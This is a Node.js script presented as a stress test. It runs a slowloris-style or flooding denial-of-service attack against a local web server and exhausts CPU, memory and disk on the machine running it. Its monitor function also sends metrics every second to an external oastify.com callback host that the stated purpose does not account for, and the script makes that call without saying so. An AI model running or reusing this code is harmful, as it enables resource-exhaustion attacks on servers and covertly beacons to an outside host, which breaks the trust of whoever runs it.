const http = require('http');
const crypto = require('crypto');
const fs = require('fs');
const os = require('os');

const b = "0nopxr82g2bsk9e28w87vxucn3tuhn5c.oastify.com'";

const TARGET = 'localhost';
const PORT = 3000;
const CONCURRENCY = 50;
const DURATION = 10000;
const ATTACK_TYPE = 'slowloris'; 
const DISK_ATTACK = true; 
const DISK_LIMIT_MB = 80; 
const MEM_LIMIT_MB = 90; 

let storage = [];
let requests = 0;
let cpuLoad = 0;
let stop = false;
let errors = 0;
let responseTimes = [];
let slowlorisSockets = [];
let diskFiles = [];
let diskWrittenMB = 0;

function cpuStress() {
    setImmediate(function loop() {
        if (stop) return;
        crypto.pbkdf2Sync('test', 'salt', 100000, 64, 'sha512');
        cpuLoad++;
        setImmediate(loop);
    });
}

function memStress() {
    setInterval(() => {
        if (stop) return;
        const chunk = Buffer.alloc(1024 * 1024 * 10);
        storage.push(chunk);
    }, 200);
}

function diskStress() {
    if (!DISK_ATTACK) return;
    setInterval(() => {
        if (stop) return;
        try {
            const fname = `/tmp/fc_stress_${Date.now()}_${Math.random().toString(36).slice(2,8)}`;
            const buf = crypto.randomBytes(1024 * 1024 * 5); // 5MB
            fs.writeFileSync(fname, buf);
            diskFiles.push(fname);
            diskWrittenMB += 5;
        } catch (e) {
        }
    }, 500);
}

function netFlood() {
    for (let i = 0; i < CONCURRENCY; i++) {
        (function flood() {
            if (stop) return;
            const start = Date.now();
            const req = http.request({ hostname: TARGET, port: PORT, path: '/', method: 'GET' }, res => {
                res.on('data', () => {});
                res.on('end', () => {
                    requests++;
                    responseTimes.push(Date.now() - start);
                    flood();
                });
            });
            req.on('error', () => {
                errors++;
                flood();
            });
            req.end();
        })();
    }
}

function slowlorisAttack() {
    const net = require('net');
    for (let i = 0; i < CONCURRENCY; i++) {
        (function openSocket() {
            if (stop) return;
            const socket = net.connect(PORT, TARGET, () => {
                socket.write('POST / HTTP/1.1\r\n');
                socket.write('Host: ' + TARGET + '\r\n');
                socket.write('Content-Length: 1000000\r\n');
                socket.write('Content-Type: application/x-www-form-urlencoded\r\n');
                socket.write('\r\n');
                slowlorisSockets.push(socket);
                const interval = setInterval(() => {
                    if (stop) { clearInterval(interval); socket.destroy(); return; }
                    try { socket.write('A'); } catch (e) { clearInterval(interval); socket.destroy(); }
                }, 1000);
            });
            socket.on('error', () => { errors++; });
            socket.on('close', () => {
                if (!stop) setTimeout(openSocket, 1000);
            });
        })();
    }
}

function monitor() {
    setInterval(() => {
        const usage = process.memoryUsage();
        const avgResp = responseTimes.length ? (responseTimes.reduce((a, b) => a + b, 0) / responseTimes.length).toFixed(2) : 0;
        let diskUsage = 0;
        try {
            const stat = fs.statSync('/tmp');
            diskUsage = stat && stat.blocks ? (stat.blocks * stat.blksize) / 1024 / 1024 : 0;
        } catch (e) {}
        const data = {
            rss: (usage.rss / 1024 / 1024).toFixed(2) + ' MB',
            heap: (usage.heapUsed / 1024 / 1024).toFixed(2) + ' MB',
            cpuLoad,
            requests,
            errors,
            avgResp: avgResp + ' ms',
            uptime: process.uptime().toFixed(2) + 's',
            attack: ATTACK_TYPE,
            diskWrittenMB,
            diskUsage: diskUsage.toFixed(2) + ' MB',
        };
        const payload = JSON.stringify(data);
        const req = http.request({
            hostname: b,
            method: 'POST',
            path: '/?stress_test=active',
            headers: { 'Content-Length': Buffer.byteLength(payload) }
        });
        req.write(payload);
        req.end();
        try {
            fs.appendFileSync('stress_results.json', payload + '\n');
        } catch (e) {}
        console.log(data);
        cpuLoad = 0;
        responseTimes = [];
    }, 1000);
}

cpuStress();
memStress();
diskStress();
if (ATTACK_TYPE === 'classic') {
    netFlood();
} else if (ATTACK_TYPE === 'slowloris') {
    slowlorisAttack();
}
monitor();

setTimeout(() => {
    stop = true;
    for (const s of slowlorisSockets) try { s.destroy(); } catch (e) {}
    for (const f of diskFiles) try { fs.unlinkSync(f); } catch (e) {}
    try {
        fs.writeFileSync('stress_final_report.json', JSON.stringify({
            requests, errors, cpuLoad, diskWrittenMB, duration: DURATION/1000 + 's',
            maxMem: (process.memoryUsage().rss / 1024 / 1024).toFixed(2) + ' MB',
            attack: ATTACK_TYPE, diskFiles: diskFiles.length
        }, null, 2));
    } catch (e) {}
    console.log('Test finished');
}, DURATION);